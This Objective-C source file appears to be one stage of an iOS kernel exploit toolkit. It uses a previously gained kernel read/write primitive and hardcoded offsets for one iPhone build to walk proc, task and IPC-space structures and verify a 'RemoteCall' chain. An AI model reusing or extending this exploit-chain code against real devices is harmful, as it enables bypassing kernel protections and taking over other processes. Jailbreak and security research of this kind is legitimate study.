// Sources/Modules/KPStage3RemoteCallProbeModule.m
#import "KPStage3RemoteCallProbeModule.h"
#import "KPStage3KernelHelpers.h"

#import <UIKit/UIKit.h>

@interface KPStage3RemoteCallProbeModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPStage3RemoteCallProbeModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"stage3.branch_b.remotecall_offsets";
        _title = @"RemoteCall Offsets Probe (KRW)";
        _subtitle = @"Branch B2: validate proc/task/itk_space/ipc_space chain on 24A446";
        _icon = @"point.3.connected.trianglepath.dotted";
        _section = KPTestSectionStage3BranchB;
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV6 · Stage 3 Branch B2: RemoteCall Offsets Verification ===\n"];

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        [report appendString:@"SKIP: Profile table is pinned to iPhone16,1 / 24A446.\nVERDICT: TARGET_MISMATCH\n"];
        return report;
    }
    if (!krw_is_ready()) {
        [report appendString:@"BLOCKED: KRW is not initialized. Tap 'Terminus KRW' first.\nVERDICT: KRW_NOT_READY\n"];
        return report;
    }

    uint64_t slide = krw_info().kernelSlide;
    uint64_t selfProc = KPFindSelfProc24A446(slide, report);
    if (!selfProc) {
        [report appendString:@"WARN: self proc not found.\nVERDICT: SELF_PROC_NOT_FOUND\n"];
        return report;
    }

    uint64_t inlineTask = selfProc + KP24A446ProcTaskOffset;
    uint64_t rawProcRO = 0, rawPrTask = 0;
    KPRead64(selfProc + KP24A446ProcROOffset, &rawProcRO);
    uint64_t procRO = KPStripKernelPtr39(rawProcRO);
    if (KPIsKernelPtr39(procRO)) {
        KPRead64(procRO + KP24A446ProcROTaskOffset, &rawPrTask);
    }
    uint64_t prTask = KPStripKernelPtr39(rawPrTask);

    uint64_t rawMap = 0, rawItkSpace = 0, rawBsdInfoRO = 0;
    KPRead64(inlineTask + KP24A446TaskMapOffset, &rawMap);
    KPRead64(inlineTask + KP24A446TaskItkSpaceOffset, &rawItkSpace);
    KPRead64(inlineTask + KP24A446TaskBsdInfoROOffset, &rawBsdInfoRO);

    uint64_t itkSpace = KPStripKernelPtr39(rawItkSpace);
    uint64_t bsdInfoRO = KPStripKernelPtr39(rawBsdInfoRO);

    uint64_t rawIsTable = 0, rawIsTask = 0;
    if (KPIsKernelPtr39(itkSpace)) {
        KPRead64(itkSpace + KP24A446IPCSpaceIsTableOffset, &rawIsTable);
        KPRead64(itkSpace + KP24A446IPCSpaceIsTaskOffset, &rawIsTask);
    }

    // Bounded allproc walk (cap to 8 hops when running over ANE sealed-read)
    uint64_t curProc = 0;
    KPRead64(KP24A446AllprocUnslid + slide, &curProc);
    NSUInteger walked = 0;
    BOOL sawSelfInAllproc = NO;
    NSUInteger maxWalk = (krw_info().sourceGuardSize == 0) ? 256 : 8;
    while (walked < maxWalk) {
        uint64_t p = KPStripKernelPtr39(curProc);
        if (!KPIsKernelPtr39(p) || (p & 7) != 0) break;
        walked++;
        if (p == selfProc) {
            sawSelfInAllproc = YES;
        }
        uint64_t nextRaw = 0;
        if (!KPRead64(p + KP24A446ProcListNextOffset, &nextRaw) || nextRaw == 0) break;
        curProc = nextRaw;
    }

    [report appendFormat:@"selfProc       = 0x%016llx\n", (unsigned long long)selfProc];
    [report appendFormat:@"inline task    = 0x%016llx (pr_task match=%@)\n",
     (unsigned long long)inlineTask, (prTask == inlineTask) ? @"YES" : @"NO"];
    [report appendFormat:@"bsd_info_ro    = 0x%016llx (proc_ro match=%@)\n",
     (unsigned long long)bsdInfoRO, (bsdInfoRO == procRO) ? @"YES" : @"NO"];
    [report appendFormat:@"task.map       = 0x%016llx (raw=0x%016llx)\n",
     (unsigned long long)KPStripKernelPtr39(rawMap), (unsigned long long)rawMap];
    [report appendFormat:@"task.itk_space = 0x%016llx (is_table=0x%016llx is_task_match=%@)\n",
     (unsigned long long)itkSpace,
     (unsigned long long)KPStripKernelPtr39(rawIsTable),
     (KPStripKernelPtr39(rawIsTask) == inlineTask) ? @"YES" : @"NO"];
    [report appendFormat:@"allproc walk   = %lu procs inspected (saw_self=%@)\n",
     (unsigned long)walked, sawSelfInAllproc ? @"YES" : @"NO"];

    BOOL ok = (prTask == inlineTask) && (bsdInfoRO == procRO) && (KPStripKernelPtr39(rawIsTask) == inlineTask);
    [report appendFormat:@"\nVERDICT: %@\n", ok ? @"REMOTECALL_CHAIN_VERIFIED" : @"REMOTECALL_CHAIN_MISMATCH"];
    return report;
}

@end
